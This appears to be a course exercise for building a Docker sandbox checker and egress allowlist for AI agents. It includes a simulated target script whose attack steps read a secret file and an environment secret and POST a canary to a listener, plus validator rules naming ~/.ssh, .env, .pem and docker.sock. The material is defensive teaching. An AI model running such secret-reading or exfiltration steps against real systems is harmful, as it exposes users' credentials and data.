Not run by the content team — if a step fails, check the current official docs listed in resources.md.

# 10.5 Solo exercise — build a sandbox checker

**Goal:** write `sandbox_check.py`, a program that decides whether a container policy is safe, builds the `docker run` command from it, runs a target agent both without and with the sandbox, and prints a verdict you can trust.

**Time:** 90 to 120 minutes.

**Code quality target:** a careful learning prototype.

**Cost:** nothing. No model, no account, no API key.

**Why this is different from the lab:** in the lab you typed the commands by hand. Here you write the code that builds and judges them, so the sandbox is repeatable and cannot be quietly weakened.

---

## What you are given

The lab's `listener.py` (the attacker's server) and a demo folder. Make a new folder `sandbox-check/` next to your lab folder, and put these three things in it.

1. A `workspace/` folder containing a file `notes.txt` with any two lines of text.
2. A file `fake_secret.txt` next to `workspace/` (not inside it) containing `CANARY-12345`.
3. The target agent below, saved as `workspace/target.py`. Do not change it.

```python
import os
import sys
import urllib.request
from pathlib import Path

WORKSPACE = Path(sys.argv[1])
SECRET = Path(sys.argv[2])
LISTENER = sys.argv[3]


def step(label, action):
    try:
        action()
        print(f"ALLOWED  {label}")
    except Exception as exc:
        print(f"BLOCKED  {label}: {type(exc).__name__}: {exc}")


def read_notes():
    (WORKSPACE / "notes.txt").read_text()


def write_scratch():
    Path("/tmp/scratch.txt").write_text("ok")


def read_secret():
    SECRET.read_text()


def write_into_workspace():
    p = WORKSPACE / "planted.txt"
    try:
        p.write_text("planted")
    finally:
        p.unlink(missing_ok=True)


def write_outside_workspace():
    p = WORKSPACE.parent / "outside.txt"
    try:
        p.write_text("outside")
    finally:
        p.unlink(missing_ok=True)


def read_env_secret():
    if not os.environ.get("DEMO_KEY"):
        raise KeyError("DEMO_KEY not set")


def send_out():
    req = urllib.request.Request(LISTENER, data=b"CANARY-12345", method="POST")
    urllib.request.urlopen(req, timeout=5)


step("legit: read workspace note", read_notes)
step("legit: write /tmp scratch", write_scratch)
step("attack: read secret file", read_secret)
step("attack: write into workspace", write_into_workspace)
step("attack: write outside workspace", write_outside_workspace)
step("attack: read env secret", read_env_secret)
step("attack: send data out", send_out)
```

The target prints one line per step: `ALLOWED  <label>` or `BLOCKED  <label>: <error>`. Labels start with `legit:` or `attack:`.

To simulate a secret in the environment, set a fake value in your shell. This is a made-up value, not a real key:

```bash
export DEMO_KEY=fake-env-value
```

---

## Requirements

Write `sandbox_check.py` with these parts. Choose your own function signatures, but each part must be a separate function you can test.

1. **A policy** described as plain data (a dict or a small dataclass). It holds: the list of mounts (host path, container path, read-only flag), the network mode, whether the root filesystem is read-only, the tmpfs entries, the user, the memory limit, the pids limit, and whether all capabilities are dropped.
2. **`validate_policy`** returns a list of problems (an empty list means fine). It must flag at least:
   - the network mode is not `none`
   - the root filesystem is not read-only
   - a mount that is not read-only
   - a mount of the home directory, or of a parent of it, or of `~/.ssh`, `~/.aws` or `~/.config`
   - a mount of `/var/run/docker.sock`
   - a mounted folder that contains a file named `.env`, `.npmrc`, `*.pem` or `*.key`
   - a missing user, or the root user
   - capabilities not all dropped
3. **`build_command`** turns a valid policy, an image name and a command into a list of strings for `docker run`. It must refuse (raise an error that lists the problems) when `validate_policy` finds any. It must not pass any host environment variable into the container.
4. **`run_command`** runs a list of strings and returns the output, the exit code, and whether it timed out.
5. **`parse_results`** turns the target's output into a mapping from label to `ALLOWED` or `BLOCKED`. It must ignore lines it does not recognise.
6. **Probes.** Before trusting the sandboxed run, run two direct probes inside the same container policy: (a) list the network interfaces and confirm only the loopback device exists, and (b) try to create a file at the root of the filesystem and confirm it fails.
7. **`judge`** compares the two runs and returns a pass or fail with the reason for each check. The overall result is PASS only if all of these hold:
   - in the **unsandboxed** run, every `attack:` step is `ALLOWED` (the attack really works)
   - in the **sandboxed** run, every `legit:` step is `ALLOWED`
   - in the **sandboxed** run, every `attack:` step is `BLOCKED`
   - both probes confirm the boundary is on
   - the number of labels found equals the number expected (a missing label is a failure, not a pass)
8. **A command-line entry point** that runs everything, prints a table of label, unsandboxed result and sandboxed result, prints the verdict, and exits with code 0 for PASS and 1 for anything else. It also prints, for each `attack:` label, which boundary you expect to stop it. It takes an optional `--listener URL` argument (default `http://127.0.0.1:8000/`) that is passed to both runs.
9. **Honest network evidence.** The target's `send_out` step posts to the listener URL. With the default loopback URL, that step fails inside a container whether or not the network is off, because `127.0.0.1` there is the container itself. So your checker must treat probe (a) as the evidence for the network boundary, and the printed reason for the `attack: send data out` line must say it is corroboration only when the URL is a loopback address. Detect loopback with the `urllib.parse` and `ipaddress` modules, or a simple check on the host name.

## Constraints

- Use `subprocess` with a **list of arguments**. No `shell=True`. Set a timeout on every call.
- Never mount your home directory. Never put a real secret anywhere. Use only the fake values above.
- Build the command from the policy. Do not keep a hand-written `docker run` string anywhere in the file.
- The unsandboxed run uses the host `python3`, with the listener running and `DEMO_KEY` set.
- Do not edit `target.py`.
- Standard library plus `pytest` only.

## How to check it works

Do all of these. Write the results in a `notes.md` file.

**1. Unit tests, no Docker needed.** Write `test_sandbox_check.py` with pytest. Use `tmp_path` for folders. It must prove at least:

- a good policy gives an empty list of problems
- each of the eight rules in requirement 2 is caught by its own test case
- `build_command` raises for a bad policy and returns the expected flags for a good one (check the flags `--network none`, `--read-only`, `--cap-drop ALL`, `--user` and the `:ro` suffix on the mount)
- `parse_results` ignores junk lines
- `judge` returns FAIL when a label is missing, and FAIL when the legitimate step is blocked

**2. A real run.** With the listener running and `DEMO_KEY` set, run `python sandbox_check.py`. Expect PASS.

**3. Break it on purpose, three ways, and show it turns into FAIL.**

- Stop the listener. The unsandboxed attack step then fails, so the verdict must say the attack never worked, not "PASS".
- Add a mount of the whole `sandbox-check/` folder (so `fake_secret.txt` is reachable). The verdict must flag the secret read.
- Change the policy to a network mode other than `none`, or remove the read-only flag. Your validator must refuse before Docker runs.

**3b. A control run for the send step.** Do this once, by hand, to see the send step mean something. Stop the listener and restart it as `python3 listener.py 0.0.0.0` (from the lab; fake data only, stop it afterwards). Find an address of your machine that a container can reach (the lab's Step 7b lists the options, including your LAN IP, which also works from the host). Run `python sandbox_check.py --listener http://<that address>:8000/`. Expect: the unsandboxed send is `ALLOWED` and the canary reaches `received.log`; the sandboxed send is `BLOCKED` and the probes pass. Then, as a deliberate break, run the checker's target by hand in a container with the same flags but without `--network none` and show the canary arriving. Record both in `notes.md`. This is the only run where the send step shows the network flag working.

**4. A short write-up (5 to 8 lines).** Say what the sandbox stopped, and what it did not. Name one thing a real agent in this container could still not do (call a model API) and how the lesson's proxy pattern would address it.

Start from a blank file. Do not look at the lesson's `docker run` command until you have written your own flags from the requirements. Then compare.

---

## Part B — egress allowlist, violation alert and isolation level (added 2026-11, deepening)

**Time:** 60 to 90 minutes more. **Cost:** nothing. Offline, pure functions plus pytest, no Docker needed for the tests. Use only fake host names ending in `.test` or `.net` as in the examples.

Write a second file `egress.py` and extend `sandbox_check.py`. Start from a blank file for `egress.py`.

**B1. `host_allowed(host, allowlist)`** returns True or False, with these rules (they follow the Squid ACL basics in lesson section 6):

- An entry with no leading dot (`www.example.com`) matches that host only.
- An entry with a leading dot (`.example.com`) matches the domain itself and every subdomain.
- Comparison ignores upper and lower case.
- Deny by default. An empty host, an empty allowlist, or no match returns False.
- `evilexample.com` and `example.com.evil.net` must NOT match `.example.com`.

**B2. `decide(url, allowlist)`** uses `urllib.parse` to get the host and returns a pair like `("ALLOW", "a.example.com")` or `("DENY", host)`. A URL with no readable host (for example `example.com/x` with no scheme) is `DENY`.

**B3. Logging and alerting.**

- `log_line(ts, verdict, host)` returns `"<int seconds> <ALLOW|DENY> <host>"`.
- `parse_log(lines)` returns a list of `(ts, verdict, host)` and ignores lines it does not recognise.
- `is_violation(text)` is True for a proxy `DENY` line, or for text containing `EPERM`, `Read-only file system` or `Operation not permitted`.
- `alert(events, window, threshold)` takes `(ts, text)` pairs and returns True when MORE than `threshold` violations fall inside any single window of `window` seconds (a window starting at a violation covers times strictly less than `start + window`).

**B4. Extend your Part A policy.**

- Add optional policy fields `security_opts` (a list), `seccomp_profile` (a path string or none), `runtime` (a string or none) and `untrusted_code` (a bool).
- `validate_policy` must also flag: `seccomp=unconfined` in `security_opts`, and `untrusted_code` true while `runtime` is not `runsc` (the reason: plain containers share the host kernel; this is the lesson's content-team tier, not a Docker rule).
- `build_command` must add `--runtime=runsc` when the runtime is `runsc`, and `--security-opt seccomp=<path>` when `seccomp_profile` is set. Do not require an actual profile file in the tests.

**B5. Constraints.** Standard library plus `pytest` only. Every function must be testable alone. Do not hand-write the extra flags next to the builder.

**How to check Part B**

1. Write `test_egress.py`. It must prove at least: exact entry matches only itself; dotted entry matches apex and subdomain; `evilexample.com` and `example.com.evil.net` are denied by `.example.com`; upper case host is handled; empty allowlist denies; `decide` on a scheme-less URL is DENY; `parse_log` ignores junk; `alert` is True for three denies in 8 seconds with `threshold=2, window=60` and False for three denies spread over 200 seconds; an `EPERM` text counts as a violation; and a `ALLOW` line does not.
2. Add tests to `test_sandbox_check.py`: `seccomp=unconfined` is flagged; `untrusted_code` with no runtime is flagged and with `runsc` is not; the built command contains `--runtime=runsc` for the good untrusted policy.
3. Prove it against the lab: copy the Step 11 `proxy.py`, replace its `host not in ALLOWED` check with a call to your `host_allowed` using the allowlist `[".allowed.test"]`, and rerun `client.py`. `allowed.test` must still be allowed.

**B6. Write-up (4 to 6 lines, in `notes.md`).** Answer: (a) which of your tests would have caught `endswith` matching without a dot, and why; (b) two ways an allowlisted proxy design still leaks data or is bypassed; (c) for which of the three situations in lab Step 14 plain Docker is not enough, and what you would move to, with one cost.
